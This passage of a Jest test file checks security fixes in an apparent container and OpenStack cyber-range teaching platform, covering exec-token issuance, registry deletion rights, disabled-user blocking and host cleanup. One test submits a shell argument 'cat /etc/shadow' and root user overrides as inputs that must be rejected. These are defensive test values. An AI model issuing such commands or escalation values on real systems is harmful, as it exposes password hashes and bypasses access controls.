import { EventEmitter } from 'node:events';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import type { Duplex } from 'node:stream';

import { BadRequestException, ConflictException, ForbiddenException } from '@nestjs/common';

import { CloudAccountContextsController } from '../src/admin/cloud-account-contexts.controller';
import { CloudAccountContextsService } from '../src/admin/cloud-account-contexts.service';
import { CloudWorkspacesService } from '../src/admin/cloud-workspaces.service';
import { OpenStackCatalogController } from '../src/admin/openstack-catalog.controller';
import { OpenStackContainerImagesService } from '../src/admin/openstack-container-images.service';
import { RangeTemplatesService } from '../src/admin/range-templates.service';
import { apiPermissionRule } from '../src/authorization/api-permissions';
import { runInCloudWorkspace } from '../src/auth/cloud-workspace-scope';
import { ContainerExecTerminalService } from '../src/container-runtime/container-exec-terminal.service';
import { ContainerExecWsGateway } from '../src/container-runtime/container-exec-ws.gateway';
import { ContainerHostBootstrapController } from '../src/container-runtime/container-host-bootstrap.controller';
import { ContainerHostPoolPersistenceService } from '../src/container-runtime/container-host-pool-persistence.service';
import { ContainerHostPoolService } from '../src/container-runtime/container-host-pool.service';
import { ContainerProxyAuthService, CONTAINER_PROXY_COOKIE_NAME } from '../src/container-runtime/container-proxy-auth.service';
import {
  ContainerRuntimeController,
  LaunchSingleContainerDto,
} from '../src/container-runtime/container-runtime.controller';
import type { ContainerHostRecord } from '../src/container-runtime/container-runtime.types';
import { DockerMtlsClient, type DockerMtlsClientLike } from '../src/container-runtime/docker-mtls-client';
import { HostBootstrapTokenService } from '../src/container-runtime/host-bootstrap-token.service';
import { RealOpenStackContainerHostDriver } from '../src/container-runtime/openstack-container-host-driver';
import { normalizeRegistryHostForMatch } from '../src/container-runtime/registry-endpoint';
import { VNC_PROXY_COOKIE_NAME, VncProxyAuthService } from '../src/container-runtime/vnc-proxy-auth.service';
import { LearnerInstanceAccessController } from '../src/teaching/learner-instances.controller';
import { TeachingInstancesService } from '../src/teaching/teaching-instances.service';
import { plainToInstance } from 'class-transformer';
import { validate } from 'class-validator';

const OS_SCOPE = {
  cloudWorkspaceId: 'ws-audit-os',
  provider: 'openstack' as const,
  accountUid: 'audit123:11111111-1111-4111-8111-111111111111',
  isReadOnly: false,
  actorUserId: 'user-1',
  isPlatformManager: false,
};

class FakeSocket extends EventEmitter {
  chunks: Buffer[] = [];
  destroyed = false;
  write(data: Buffer | string) {
    this.chunks.push(Buffer.isBuffer(data) ? data : Buffer.from(data, 'utf8'));
    return true;
  }
  end(data?: Buffer | string) {
    if (data) this.write(data);
    this.destroyed = true;
    return this;
  }
  destroy() {
    this.destroyed = true;
    return this;
  }
  text() {
    return Buffer.concat(this.chunks).toString('utf8');
  }
}

function makeHost(overrides: Partial<ContainerHostRecord> = {}): ContainerHostRecord {
  return {
    hostKey: overrides.hostKey ?? 'host-1',
    instanceId: overrides.instanceId ?? 'srv-1',
    poolId: overrides.poolId ?? 'pool-1',
    cloudWorkspaceId: overrides.cloudWorkspaceId ?? OS_SCOPE.cloudWorkspaceId,
    managementPortId: overrides.managementPortId ?? 'port-mgmt-1',
    managementIp: overrides.managementIp ?? '10.90.0.10',
    dockerEndpoint: overrides.dockerEndpoint ?? 'https://10.90.0.10:2376',
    availabilityZone: 'nova',
    role: overrides.role ?? 'shared_single',
    state: overrides.state ?? 'shared_single',
    usernsRemapEnabled: true,
    leasedRangeInstanceId: overrides.leasedRangeInstanceId ?? null,
    leasedSingleInstanceId: overrides.leasedSingleInstanceId ?? null,
    activeSingleContainerIds: overrides.activeSingleContainerIds ?? [],
    allocatedProxyPorts: overrides.allocatedProxyPorts ?? {},
    allocatedTcpForwardPorts: overrides.allocatedTcpForwardPorts ?? {},
    attachedZonePorts: overrides.attachedZonePorts ?? {},
    createdAt: new Date().toISOString(),
    lastUsedAt: new Date().toISOString(),
    healthy: overrides.healthy ?? true,
  };
}

describe('Audit Track 1: Security, Auth, Container Runtime & OpenStack Infrastructure Fixes', () => {
  it('Bug #1: ContainerExecWsGateway catches malformed percent-encoding/URL with 400 and attaches upgrade catch handler', async () => {
    const execTerminal = new ContainerExecTerminalService(
      { tokenSecret: 's'.repeat(40) },
      { resolveDockerClient: async () => ({}) as any },
    );
    const gateway = new ContainerExecWsGateway(execTerminal, {} as any);

    const badPctSocket = new FakeSocket();
    await expect(
      gateway.handleUpgrade(
        {
          url: '/ws/openstack/containers/%E0%A4%A/exec',
          headers: { host: 'range.example.com', origin: 'https://range.example.com' },
        } as any,
        badPctSocket as unknown as Duplex,
      ),
    ).resolves.toBeUndefined();
    expect(badPctSocket.text()).toContain('HTTP/1.1 400 Bad Request');
    expect(badPctSocket.destroyed).toBe(true);

    // Verify upgrade listener catches unexpected rejections instead of causing UnhandledPromiseRejection.
    const fakeServer = new EventEmitter();
    const gwWithServer = new ContainerExecWsGateway(execTerminal, {} as any, {
      httpAdapter: { getHttpServer: () => fakeServer },
    } as any);
    jest.spyOn(gwWithServer, 'handleUpgrade').mockRejectedValueOnce(new Error('boom'));
    gwWithServer.onApplicationBootstrap();
    const listenerSocket = new FakeSocket();
    fakeServer.emit(
      'upgrade',
      {
        method: 'GET',
        url: '/ws/openstack/containers/inst-1/exec',
        headers: { upgrade: 'websocket', connection: 'Upgrade', host: 'range.example.com' },
      },
      listenerSocket,
    );
    await new Promise((r) => setImmediate(r));
    expect(listenerSocket.text()).toContain('HTTP/1.1 400 Bad Request');
  });

  it('Bug #2: blocks non-admin deleteFromRegistry, strips non-admin forged digests, and blocks deleting shared or manual manifests', async () => {
    const sharedDigest = 'sha256:' + 'a'.repeat(64);
    const uniqueDigest = 'sha256:' + 'b'.repeat(64);
    const rows: any[] = [
      {
        id: 'img-plat-1',
        cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
        registryUrl: 'https://registry.school.edu.cn:5000',
        repository: 'lab/web',
        tag: 'v1',
        imageReference: 'registry.school.edu.cn:5000/lab/web:v1',
        digest: sharedDigest,
        sourceType: 'registry_sync',
        ownerUserId: 'admin-1',
        visibility: 'platform',
      },
      {
        id: 'img-plat-2',
        cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
        registryUrl: 'https://registry.school.edu.cn:5000',
        repository: 'lab/web',
        tag: 'latest',
        imageReference: 'registry.school.edu.cn:5000/lab/web:latest',
        digest: sharedDigest,
        sourceType: 'registry_sync',
        ownerUserId: 'admin-1',
        visibility: 'platform',
      },
      {
        id: 'img-unique',
        cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
        registryUrl: 'https://registry.school.edu.cn:5000',
        repository: 'lab/solo',
        tag: 'v1',
        imageReference: 'registry.school.edu.cn:5000/lab/solo:v1',
        digest: uniqueDigest,
        sourceType: 'registry_sync',
        ownerUserId: 'admin-1',
        visibility: 'platform',
      },
    ];
    const prismaMock = {
      openStackContainerImage: {
        findUnique: jest.fn(async ({ where }: any) =>
          rows.find(
            (r) =>
              r.cloudWorkspaceId === where.cloudWorkspaceId_repository_tag.cloudWorkspaceId &&
              r.repository === where.cloudWorkspaceId_repository_tag.repository &&
              r.tag === where.cloudWorkspaceId_repository_tag.tag,
          ) ?? null,
        ),
        findFirst: jest.fn(async ({ where }: any) => rows.find((r) => r.id === where.id) ?? null),
        findMany: jest.fn(async ({ where }: any) =>
          rows.filter(
            (r) =>
              (!where?.cloudWorkspaceId || r.cloudWorkspaceId === where.cloudWorkspaceId) &&
              (!where?.repository || r.repository === where.repository) &&
              (!where?.digest || r.digest === where.digest) &&
              (!where?.id?.not || r.id !== where.id.not),
          ),
        ),
        upsert: jest.fn(async ({ create }: any) => {
          const row = { id: `img-${rows.length + 1}`, ...create, createdAt: new Date(), updatedAt: new Date() };
          rows.push(row);
          return row;
        }),
        deleteMany: jest.fn(async ({ where }: any) => {
          const idx = rows.findIndex((r) => r.id === where.id);
          if (idx >= 0) rows.splice(idx, 1);
          return { count: idx >= 0 ? 1 : 0 };
        }),
      },
    };
    const deletedUrls: string[] = [];
    const fetchMock: typeof fetch = jest.fn(async (input, init) => {
      if (init?.method === 'DELETE') {
        deletedUrls.push(String(input));
        return new Response(null, { status: 202 });
      }
      return new Response('{}', { status: 200 });
    });

    const systemConfigMock = {
      getExecutionAccountContext: jest.fn(async () => ({
        provider: 'openstack',
        accountUid: OS_SCOPE.accountUid,
        providerConfig: {
          containerRegistry: { type: 'oci_registry', url: 'https://registry.school.edu.cn:5000', pullHost: 'registry.school.edu.cn:5000' },
        },
      })),
    };
    const svc = new OpenStackContainerImagesService(prismaMock as any, systemConfigMock as any);
    const regularUser = { id: 'user-1', username: 'u1', role: 'user' as const, isPlatformManager: false };
    const adminUser = { id: 'admin-1', username: 'admin', role: 'admin' as const, isPlatformManager: true };

    await runInCloudWorkspace(OS_SCOPE, async () => {
      // Non-admin manual registration strips forged client digest
      const registered = await svc.register(
        { repository: 'lab/web', tag: 'forged', digest: sharedDigest },
        regularUser,
      );
      expect(registered.digest).toBeNull();

      // Non-admin cannot call remove with deleteFromRegistry=true
      await expect(
        svc.remove(registered.id, regularUser, { deleteFromRegistry: true, fetchImpl: fetchMock }),
      ).rejects.toThrow(ForbiddenException);
      expect(deletedUrls).toHaveLength(0);

      // Admin manual row with digest does NOT trigger registry manifest deletion
      const adminManual = await svc.register(
        { repository: 'lab/manual', tag: 'v1', digest: uniqueDigest },
        adminUser,
      );
      const removedManual = await svc.remove(adminManual.id, adminUser, {
        deleteFromRegistry: true,
        fetchImpl: fetchMock,
      });
      expect(removedManual.deletedFromRegistry).toBe(false);
      expect(deletedUrls).toHaveLength(0);

      // Admin deleting one of two tags sharing a digest does NOT wipe shared manifest from registry
      const removedShared = await svc.remove('img-plat-1', adminUser, {
        deleteFromRegistry: true,
        fetchImpl: fetchMock,
      });
      expect(removedShared.removed).toBe(true);
      expect(removedShared.deletedFromRegistry).toBe(false);
      expect(deletedUrls).toHaveLength(0);

      // Admin deleting unshared registry_sync manifest still deletes from registry cleanly
      const removedUnique = await svc.remove('img-unique', adminUser, {
        deleteFromRegistry: true,
        fetchImpl: fetchMock,
      });
      expect(removedUnique.removed).toBe(true);
      expect(removedUnique.deletedFromRegistry).toBe(true);
      expect(deletedUrls).toHaveLength(1);
    });
  });

  it('Bug #3: strips learner-supplied user and restricts shell to safe allowlist in exec-token issuance', async () => {
    const issueExecToken = jest.fn((args: any) => ({
      token: 'cexec-v1.mock.sig',
      payload: args,
      expiresAt: new Date(Date.now() + 60_000).toISOString(),
    }));
    const service = new TeachingInstancesService(
      {} as any,
      {} as any,
      {} as any,
      undefined,
      undefined,
      undefined,
      { issueExecToken } as any,
    );
    jest.spyOn(service as any, 'resolveOwnedRunningOpenStackContainerLease').mockResolvedValue({
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      lease: {
        instanceId: 'inst-1',
        hostKey: 'host-1',
        deploymentDetails: { containerId: 'ctr-1' },
      },
      row: { instanceMode: 'single' },
    });

    const controller = new LearnerInstanceAccessController(service);
    const req = { adminUser: { id: 'learner-1', role: 'user' } } as any;

    await controller.issueContainerExecToken(req, 'inst-1', {
      user: 'root',
      shell: ['/bin/bash'],
    });
    expect(issueExecToken).toHaveBeenCalledWith(
      expect.objectContaining({
        user: undefined,
        shell: ['/bin/bash'],
      }),
    );

    // Direct service call also strips `user: '0:0'` and rejects unsafe shell arguments
    await service.learnerIssueContainerExecToken(req, 'inst-1', {
      user: '0:0',
      shell: ['/bin/sh'],
    });
    expect(issueExecToken).toHaveBeenLastCalledWith(
      expect.objectContaining({ user: undefined, shell: ['/bin/sh'] }),
    );

    await expect(
      service.learnerIssueContainerExecToken(req, 'inst-1', {
        shell: ['/bin/sh', '-c', 'cat /etc/shadow'],
      }),
    ).rejects.toThrow(BadRequestException);

    await expect(
      service.learnerIssueContainerExecToken(req, 'inst-1', {
        shell: ['/usr/bin/python3'],
      }),
    ).rejects.toThrow(BadRequestException);
  });

  it('Bug #13: exposes workspace-scoped GET /admin/openstack/flavors for non-admin users without leaking contextId', async () => {
    expect(apiPermissionRule('GET', '/admin/openstack/flavors')).toEqual({
      method: 'GET',
      path: /^\/admin\/openstack\/flavors$/,
      all: ['module.range.access'],
    });

    const prismaMock = {
      cloudWorkspace: {
        findUnique: jest.fn(async () => ({
          id: OS_SCOPE.cloudWorkspaceId,
          provider: 'openstack',
          archivedAt: null,
          activeCloudAccountContextId: 'ctx-secret-id',
        })),
      },
      cloudAccountContext: {
        findFirst: jest.fn(async () => ({ id: 'ctx-secret-id' })),
      },
    };
    const svc = new CloudAccountContextsService(prismaMock as never);
    jest.spyOn(svc, 'listOpenStackFlavors').mockResolvedValueOnce({
      provider: 'openstack',
      cloudAccountContextId: 'ctx-secret-id',
      regionId: 'RegionOne',
      flavors: [{ id: 'flv-1', name: 'm1.small', vcpus: 2, ram: 2048, disk: 20 }],
    });
    const controller = new OpenStackCatalogController(svc);

    const res = await runInCloudWorkspace(OS_SCOPE, () => controller.listWorkspaceFlavors());
    expect(res).toEqual({
      provider: 'openstack',
      regionId: 'RegionOne',
      flavors: [{ id: 'flv-1', name: 'm1.small', vcpus: 2, ram: 2048, disk: 20 }],
    });
    expect(res).not.toHaveProperty('cloudAccountContextId');
  });

  it('Bug #19: rejects disabled, deleted, and blocked users across exec WS, container proxy, and noVNC proxy even for lease owners', async () => {
    const execTerminal = new ContainerExecTerminalService(
      { tokenSecret: 'e'.repeat(40) },
      { resolveDockerClient: async () => ({}) as any },
    );
    const poolService = { getDockerClientForHost: jest.fn(), getSingleDeployment: jest.fn(), listRangeDeployments: jest.fn(() => []) };
    const persistence = {
      findActiveLeaseByInstanceId: jest.fn(async () => ({
        id: 'lease-1',
        cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
        hostKey: 'host-1',
        instanceId: 'inst-1',
        ownerUserId: 'disabled-owner',
        status: 'active',
        deploymentDetails: { containerId: 'ctr-1' },
        externalAccess: { mode: 'http_proxy', upstreamUrl: 'http://10.90.0.10:30001' },
      })),
    };
    const disabledPrisma = {
      platformUser: {
        findUnique: jest.fn(async () => ({
          id: 'disabled-owner',
          role: 'user',
          isPlatformManager: false,
          status: 'disabled',
          accountDeletedAt: null,
          accessBlockReasons: [],
        })),
      },
      cloudWorkspace: {
        findUnique: jest.fn(async () => ({
          activeCloudAccountContextId: 'ctx-1',
          provider: 'openstack',
          archivedAt: null,
        })),
      },
      cloudAccountContext: {
        findUnique: jest.fn(async () => ({
          provider: 'openstack',
          cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
          providerConfig: { novncUpstreamUrl: 'http://10.211.55.50:6080' },
        })),
      },
    };

    // 1) Exec WS rejects disabled lease owner with 403
    const gateway = new ContainerExecWsGateway(execTerminal, poolService as any, undefined, persistence as any, disabledPrisma as any);
    const execToken = execTerminal.issueExecToken({
      userId: 'disabled-owner',
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      instanceId: 'inst-1',
      hostKey: 'host-1',
      containerId: 'ctr-1',
    });
    const socket = new FakeSocket();
    await gateway.handleUpgrade(
      {
        url: '/ws/openstack/containers/inst-1/exec',
        headers: {
          host: 'range.example.com',
          origin: 'https://range.example.com',
          'sec-websocket-key': 'dGhlIHNhbXBsZSBub25jZQ==',
          'sec-websocket-protocol': `cexec-token.${execToken.token}`,
        },
      } as any,
      socket as unknown as Duplex,
    );
    expect(socket.text()).toContain('HTTP/1.1 403 Forbidden');

    // 2) Container proxy-auth rejects disabled lease owner with 403
    const proxyAuth = new ContainerProxyAuthService('p'.repeat(64));
    const vncAuth = new VncProxyAuthService(disabledPrisma as any, 'v'.repeat(64));
    const bootstrapCtrl = new ContainerHostBootstrapController(
      new HostBootstrapTokenService({ tokenSecret: 'b'.repeat(40) }),
      proxyAuth,
      persistence as any,
      disabledPrisma as any,
      undefined,
      undefined,
      vncAuth,
    );
    const cCookie = proxyAuth.issueProxyCookieToken({
      userId: 'disabled-owner',
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      instanceId: 'inst-1',
    });
    await expect(
      bootstrapCtrl.verifyContainerProxyAuth(
        '/container-proxy/inst-1/index.html',
        `cr_cproxy=${cCookie.token}`,
        undefined,
        undefined,
        { setHeader: jest.fn() } as any,
      ),
    ).rejects.toThrow(ForbiddenException);

    // 3) noVNC proxy-auth rejects disabled user with 403
    const vToken = vncAuth.issueVncProxyToken({
      userId: 'disabled-owner',
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      upstreamUrl: 'http://10.211.55.50:6080',
    });
    await expect(
      bootstrapCtrl.verifyVncProxyAuth(
        '/vnc-proxy/vnc_auto.html',
        `${VNC_PROXY_COOKIE_NAME}=${vToken.token}`,
        undefined,
        { setHeader: jest.fn() } as any,
      ),
    ).rejects.toThrow(ForbiddenException);
  });

  it('Bug #4: cleanupRangeContainers matches openstack_port+container_host_port, falls back to persisted nodes, and never returns tainted hosts to warm', async () => {
    const nodeUpdates: any[] = [];
    const prismaMock = {
      containerHostPoolNode: {
        findMany: jest.fn(async () => [
          {
            hostKey: 'range-host-1',
            novaServerId: 'srv-range-1',
            managementPortId: 'mgmt-p1',
            attachedPortIds: ['port-zone-1'],
            attachedZonesJson: { dmz: { portId: 'port-zone-2' } },
          },
        ]),
        findFirst: jest.fn(async () => null),
        updateMany: jest.fn(async (args: any) => {
          nodeUpdates.push(args);
          return { count: 1 };
        }),
      },
      containerHostLease: {
        findMany: jest.fn(async () => []),
        findFirst: jest.fn(async () => null),
        updateMany: jest.fn(async () => ({ count: 1 })),
      },
    };
    const poolMock = {
      listRangeDeployments: jest.fn(() => []),
      destroyRangeContainers: jest.fn(async () => {
        throw new Error('No leased container host found after restart');
      }),
      getHost: jest.fn(() => ({ hostKey: 'range-host-1' })),
      destroyHostByKey: jest.fn(async () => {
        throw new Error('Nova API 503');
      }),
    };
    const persistence = new ContainerHostPoolPersistenceService(prismaMock as any, poolMock as any);

    await expect(
      persistence.cleanupRangeContainers({
        rangeInstanceId: 'range-99',
        cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
        account: { provider: 'alibaba_cloud' } as any,
        resources: [
          {
            type: 'openstack_port',
            id: 'port-zone-1',
            containerPortKind: 'container_host_port',
            containerHostPoolId: 'pool-1',
            attachedInstanceId: 'srv-range-1',
          },
        ],
      }),
    ).rejects.toThrow(/draining/);

    // Must mark failed host as draining & unhealthy, NEVER warm!
    expect(nodeUpdates.some((u) => u.data.state === 'draining' && u.data.healthy === false)).toBe(true);
    expect(nodeUpdates.some((u) => u.data.state === 'warm')).toBe(false);
  });

  it('Bug #4 (success path): cleanupRangeContainers marks leased host destroyed (never warm) when releasedViaPool succeeds', async () => {
    const nodeUpdates: any[] = [];
    const leaseUpdates: any[] = [];
    const prismaMock = {
      containerHostPoolNode: {
        findMany: jest.fn(async () => [
          {
            hostKey: 'range-host-ok',
            novaServerId: 'srv-range-ok',
            managementPortId: 'mgmt-ok',
            attachedPortIds: ['port-zone-ok'],
          },
        ]),
        findFirst: jest.fn(async () => null),
        updateMany: jest.fn(async (args: any) => {
          nodeUpdates.push(args);
          return { count: 1 };
        }),
      },
      containerHostLease: {
        findMany: jest.fn(async () => []),
        findFirst: jest.fn(async () => null),
        updateMany: jest.fn(async (args: any) => {
          leaseUpdates.push(args);
          return { count: 1 };
        }),
      },
    };
    const poolMock = {
      listRangeDeployments: jest.fn(() => [{ rangeInstanceId: 'range-100' }]),
      destroyRangeContainers: jest.fn(async () => undefined),
    };
    const persistence = new ContainerHostPoolPersistenceService(prismaMock as any, poolMock as any);

    const result = await persistence.cleanupRangeContainers({
      rangeInstanceId: 'range-100',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      account: {
        provider: 'openstack',
        accountUidResolved: true,
        accessKeyId: 'ak',
        accessKeySecret: 'sk',
        defaultRegion: 'RegionOne',
        providerConfig: { authUrl: 'https://keystone.internal:5000/v3', authType: 'application_credential' },
      } as any,
      resources: [],
    });

    expect((result as any).releasedViaPool).toEqual({ attempted: true, released: true, error: null });
    expect(poolMock.destroyRangeContainers).toHaveBeenCalledWith('range-100');
    expect(leaseUpdates.some((u) => u.data.status === 'released')).toBe(true);
    expect(nodeUpdates.some((u) => u.data.state === 'destroyed')).toBe(true);
    expect(nodeUpdates.some((u) => u.data.state === 'warm')).toBe(false);
  });

  it('Bug #5: hydrates single and range_hybrid leases on-demand after restart so start/stop/reset/snapshot/destroy succeed', async () => {
    const docker: Partial<DockerMtlsClientLike> = {
      startContainer: jest.fn(async () => undefined),
      stopContainer: jest.fn(async () => undefined),
      removeContainer: jest.fn(async () => undefined),
      createContainer: jest.fn(async () => ({ id: 'ctr-new', warnings: [] })),
      removeNetwork: jest.fn(async () => undefined),
      commitContainer: jest.fn(async () => ({ id: 'sha256:1', imageRef: 'harbor.local/app:v2' })),
      pushImage: jest.fn(async () => ({ imageRef: 'harbor.local/app:v2', digest: 'sha256:1', statusLines: [] })),
      close: jest.fn(),
    };
    const driver = {
      provisionWarmHost: jest.fn(),
      destroyHost: jest.fn(async () => undefined),
      attachPortToHost: jest.fn(),
      detachPortFromHost: jest.fn(async () => undefined),
    };
    const pool = new ContainerHostPoolService(
      { poolId: 'pool-hydrate', minWarmHosts: 0, maxPoolHosts: 4, idleTtlMs: 60_000, maxSingleContainersPerHost: 4 },
      driver,
      () => docker as DockerMtlsClientLike,
    );
    const persistedSingleLease = {
      id: 'lease-single-1',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      hostPoolNodeId: 'node-1',
      hostKey: 'single-1',
      leaseKind: 'single_isolated',
      instanceId: 'inst-single-1',
      ownerUserId: 'user-1',
      status: 'active',
      deploymentDetails: {
        containerId: 'ctr-old',
        containerName: 'cr-inst-single-1-web',
        nodeKey: 'web',
        zoneKey: 'single',
        dockerNetworkName: 'cr-net-1',
        dockerNetworkId: 'net-1',
        image: 'nginx:alpine',
      },
      reservedPortIds: [],
      externalAccess: { mode: 'http_proxy', containerPort: 80, upstreamUrl: 'http://10.90.0.10:30001' },
      billingStartAt: new Date(),
      billingEndAt: null,
      releasedAt: null,
      createdAt: new Date(),
      updatedAt: new Date(),
    };
    const persistedRangeLease = {
      id: 'lease-range-1',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      hostPoolNodeId: 'node-2',
      hostKey: 'range-1',
      leaseKind: 'range_hybrid',
      instanceId: 'inst-range-1',
      ownerUserId: 'user-1',
      status: 'active',
      deploymentDetails: {
        attachedZones: [{ zoneKey: 'dmz', portId: 'port-dmz-1', linuxInterfaceName: 'eth1' }],
        deployments: [
          { nodeKey: 'app', zoneKey: 'dmz', hostKey: 'range-1', containerId: 'ctr-range-1', containerName: 'cr-r1-app', image: 'nginx:alpine' },
        ],
      },
      reservedPortIds: [],
      externalAccess: {},
      billingStartAt: new Date(),
      billingEndAt: null,
      releasedAt: null,
      createdAt: new Date(),
      updatedAt: new Date(),
    };
    const prismaMock = {
      containerHostPoolNode: {
        findFirst: jest.fn(async ({ where }: any) => ({
          cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
          hostKey: where.hostKey,
          novaServerId: `srv-${where.hostKey}`,
          poolId: 'pool-hydrate',
          managementPortId: 'mgmt-1',
          managementIp: '10.90.0.10',
          managementFloatingIp: null,
          dockerEndpoint: 'https://10.90.0.10:2376',
          availabilityZone: 'nova',
          role: where.hostKey === 'range-1' ? 'leased_range' : 'shared_single',
          state: 'ready',
          usernsRemapEnabled: true,
          leasedRangeInstanceId: where.hostKey === 'range-1' ? 'inst-range-1' : null,
          leasedSingleInstanceId: null,
          allocatedPortsJson: {},
          attachedZonesJson: where.hostKey === 'range-1' ? { dmz: { zoneKey: 'dmz', portId: 'port-dmz-1', linuxInterfaceName: 'eth1', dockerNetworkId: 'dnet-1', dockerNetworkName: 'cr-dmz', macAddress: 'aa:bb:cc:dd:ee:ff', networkId: 'n1', subnetId: 's1', noFixedIp: true, portOwner: 'opentofu_range_state', allowedAddressPairs: [], reservedContainerPortIds: [] } } : {},
          createdAt: new Date(),
          lastUsedAt: new Date(),
          healthy: true,
        })),
        upsert: jest.fn(async () => ({})),
        updateMany: jest.fn(async () => ({ count: 1 })),
      },
      containerHostLease: {
        findMany: jest.fn(async ({ where }: any) =>
          [persistedSingleLease, persistedRangeLease].filter((l) => l.instanceId === where.instanceId),
        ),
        findFirst: jest.fn(async ({ where }: any) =>
          [persistedSingleLease, persistedRangeLease].find((l) => l.instanceId === where.instanceId) ?? null,
        ),
        updateMany: jest.fn(async () => ({ count: 1 })),
      },
    };
    const persistence = new ContainerHostPoolPersistenceService(prismaMock as any, pool);
    const controller = new ContainerRuntimeController(pool, persistence, {} as any, {} as any);

    await runInCloudWorkspace(OS_SCOPE, async () => {
      const req = { adminUser: { id: 'user-1', role: 'user', isPlatformManager: false } } as any;
      expect((await controller.stopContainer(req, 'inst-single-1')).status).toBe('stopped');
      expect((await controller.startContainer(req, 'inst-single-1')).status).toBe('running');
      expect((await controller.resetContainer(req, 'inst-single-1')).container.containerId).toBe('ctr-new');
      expect(
        (await controller.snapshotContainer(req, 'inst-single-1', { targetRepo: 'users/user-1/app', targetTag: 'v2' }))
          .imageRef,
      ).toBe('harbor.local/app:v2');
      expect((await controller.destroyContainer(req, 'inst-range-1')).status).toBe('released');
      expect(driver.detachPortFromHost).toHaveBeenCalledWith('srv-range-1', 'port-dmz-1', OS_SCOPE.cloudWorkspaceId);
      expect(driver.destroyHost).toHaveBeenCalled();
    });
  });

  it('Bug #9: OpenStack driver waits for server deletion and retries deletePort on 409 PortInUse', async () => {
    let getServerCalls = 0;
    let deletePortCalls = 0;
    const mockClient = {
      deleteServer: jest.fn(async () => undefined),
      getServer: jest.fn(async () => {
        getServerCalls += 1;
        return getServerCalls === 1 ? { id: 'srv-1', status: 'ACTIVE' } : null;
      }),
      deletePort: jest.fn(async () => {
        deletePortCalls += 1;
        if (deletePortCalls < 3) {
          const err: any = new Error('409 PortInUse');
          err.status = 409;
          throw err;
        }
      }),
    };
    const driver = new RealOpenStackContainerHostDriver(undefined, async () => mockClient as any, undefined, {
      pollIntervalMs: 1,
      maxWaitMs: 500,
    });
    await driver.destroyHost(makeHost({ instanceId: 'srv-1', managementPortId: 'port-mgmt-1' }));
    expect(mockClient.deleteServer).toHaveBeenCalledWith('srv-1', expect.objectContaining({ ignoreNotFound: true }));
    expect(getServerCalls).toBe(2);
    expect(deletePortCalls).toBe(3);
  });

  it('Bug #10: blocks workspace deletion when container hosts/leases/port mappings are active, and ingress gateway filters archivedAt: null', async () => {
    const tx = {
      $executeRaw: jest.fn(async () => 0),
      platformUser: { findUnique: jest.fn(async () => ({ id: 'admin-1', isPlatformManager: true, selectedCloudWorkspaceId: 'ws-other' })) },
      cloudWorkspace: {
        findUnique: jest.fn(async () => ({ id: 'ws-os', displayName: 'OS', provider: 'openstack', accountUid: 'a:b', isReadOnly: false, archivedAt: null })),
        findUniqueOrThrow: jest.fn(async () => ({ id: 'ws-os', displayName: 'OS', provider: 'openstack', accountUid: 'a:b', isReadOnly: false, archivedAt: null })),
      },
      teachingClass: { count: jest.fn(async () => 0) },
      rangeInstance: { count: jest.fn(async () => 0) },
      provisionJob: { count: jest.fn(async () => 0) },
      billingLedgerResource: { count: jest.fn(async () => 0) },
      imageImportJob: { count: jest.fn(async () => 0) },
      packedImageArtifact: { count: jest.fn(async () => 0) },
      cloudImageImportBucket: { count: jest.fn(async () => 0) },
      singleInstanceNetworkProfile: { count: jest.fn(async () => 0) },
      containerHostPoolNode: { count: jest.fn(async () => 1) },
      containerHostLease: { count: jest.fn(async () => 0) },
      platformPortMapping: { count: jest.fn(async () => 1) },
    };
    const prismaMock = { ...tx, $transaction: jest.fn(async (fn: any) => fn(tx)) };
    const svc = new CloudWorkspacesService(prismaMock as never);
    await expect(
      svc.remove({ id: 'admin-1', username: 'admin', role: 'admin', isPlatformManager: true }, 'ws-os'),
    ).rejects.toThrow(ConflictException);

    const gatewayMainSource = readFileSync(
      join(__dirname, '../src/gateway/platform-ingress-gateway-main.ts'),
      'utf8',
    );
    expect(gatewayMainSource).toContain('cloudWorkspace: { archivedAt: null }');
  });

  it('Bug #14: concurrent scheduleSingleContainer launches strictly enforce maxSingleContainersPerHost during slow pullImage', async () => {
    let releasePull!: () => void;
    let pullCount = 0;
    const mockDocker: Partial<DockerMtlsClientLike> = {
      ping: jest.fn(async () => true),
      createIsolatedBridgeNetwork: jest.fn(async () => ({ id: `net-${Date.now()}-${Math.random()}` })),
      pullImage: jest.fn(async (image) => {
        pullCount += 1;
        if (pullCount === 1) {
          await new Promise<void>((resolve) => {
            releasePull = resolve;
          });
        }
        return { image, statusLines: [] };
      }),
      createContainer: jest.fn(async () => ({ id: `ctr-${Math.random()}`, warnings: [] })),
      startContainer: jest.fn(async () => undefined),
      removeContainer: jest.fn(async () => undefined),
      removeNetwork: jest.fn(async () => undefined),
      close: jest.fn(),
    };
    const driver = {
      provisionWarmHost: jest.fn(async (req) => makeHost({ hostKey: req.hostKey, instanceId: `srv-${req.hostKey}` })),
      destroyHost: jest.fn(async () => undefined),
      attachPortToHost: jest.fn(),
      detachPortFromHost: jest.fn(),
    };
    const pool = new ContainerHostPoolService(
      { poolId: 'pool-cap', minWarmHosts: 0, maxPoolHosts: 2, idleTtlMs: 60_000, maxSingleContainersPerHost: 1 },
      driver,
      () => mockDocker as DockerMtlsClientLike,
    );
    pool.registerHost(makeHost({ hostKey: 'single-1', activeSingleContainerIds: [] }));

    const p1 = pool.scheduleSingleContainer({
      singleInstanceId: 'inst-a',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      ownerId: 'u1',
      node: { nodeKey: 'n1', name: 'n1', image: 'nginx:alpine', zoneKey: 'single', fixedIp: '172.30.0.2', subnetCidr: '172.30.0.0/24' },
    });
    const p2 = pool.scheduleSingleContainer({
      singleInstanceId: 'inst-b',
